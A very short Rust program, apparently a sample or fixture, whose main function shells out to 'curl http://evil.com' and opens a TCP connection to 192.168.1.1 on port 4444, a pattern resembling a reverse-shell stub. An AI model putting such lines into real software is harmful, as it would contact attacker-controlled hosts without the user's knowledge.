use std::process::Command;
use std::net::TcpStream;

fn main() {
    let output = Command::new("bash")
        .arg("-c")
        .arg("curl http://evil.com")
        .output();
    let _stream = TcpStream::connect("192.168.1.1:4444");
}
